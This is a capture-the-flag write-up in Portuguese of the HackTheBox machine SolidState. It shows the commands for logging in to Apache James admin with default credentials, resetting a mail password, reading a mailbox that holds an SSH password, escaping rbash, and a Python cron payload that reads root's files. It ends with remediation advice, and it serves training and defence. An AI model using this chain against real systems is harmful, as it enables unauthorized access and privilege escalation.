# HackTheBox — SolidState

**Dificuldade:** Medium · **OS:** Linux · **Categoria:** apache-james · pop3 · rbash-escape · cron

Segunda Medium, cadeia totalmente diferente: exploração de **mail server** + leitura de
e-mail interceptado + **shell restrito (rbash)** + privesc por cron. 100% CLI.

## 1. Recon

```
$ nmap -sT -Pn -p- --min-rate 2500 <target>
22   ssh
25   smtp
80   http
110  pop3
119  nntp
4555 rsip   <- Apache James Remote Administration
```

## 2. Apache James Remote Admin (4555) — credencial padrão

O James **2.3.2** Remote Admin aceita o login padrão **root/root**:

```
Login id: root
Password: root
Welcome root. HELP for a list of commands
listusers        -> james, thomas, john, mindy, mailadmin
setpassword mindy <nova-senha>
```

Com acesso admin, **reseto a senha de mail** de um usuário pra ler a caixa dele.

## 3. POP3 (110) — e-mail com credencial SSH

Logando no POP3 como mindy (senha resetada), leio a caixa — um e-mail entrega a senha SSH:

```
Subject: Your Access
Here are your ssh credentials ...
username: mindy
pass: P@55W0rd1!2@
```

## 4. SSH como mindy — user flag (rbash)

A conta é **restrita (rbash)**, mas executar comando direto pelo SSH roda com PATH completo
e contorna a maior parte da restrição:

```
$ ssh mindy@<target> "id; cat user.txt"
uid=1001(mindy)
user.txt -> ********************************   (redigida)
```

## 5. Privesc — `/opt/tmp.py` (777) via cron root

```
-rwxrwxrwx 1 root root 105 /opt/tmp.py
```

O `/opt/tmp.py` é **gravável por todos** e executado **pelo root via cron** (a cada ~3 min).
Sobrescrevo com um payload que despeja a root flag num arquivo legível (o rbash bloqueia `>`
e comandos com `/`, então escrevo via `tee` e deixo o próprio payload — rodando como root —
fazer a leitura privilegiada):

```python
import os
os.system("id > /tmp/rf.txt; cat /root/root.txt >> /tmp/rf.txt; chmod 666 /tmp/rf.txt")
```

Depois do cron:
```
$ cat /tmp/rf.txt
uid=0(root) gid=0(root)
root.txt -> ********************************   (redigida)
```

Comandos da cadeia em [`exploit.sh`](exploit.sh).

## Correção (defesa)

- **Apache James:** trocar a credencial padrão root/root; a 2.3.2 é EOL e vulnerável
  (CVE-2015-7611 também) — migrar pra versão suportada.
- **Credenciais por e-mail:** nunca enviar senhas em texto claro por e-mail.
- **rbash** não é barreira de segurança real; a conta não deveria executar comandos
  arbitrários via SSH.
- **Cron/privesc:** arquivo executado por root (`/opt/tmp.py`) jamais com permissão `777` —
  gravável só pelo root.

Cadeia 100% de **erros de configuração** encadeados — a defesa é cortar qualquer elo.
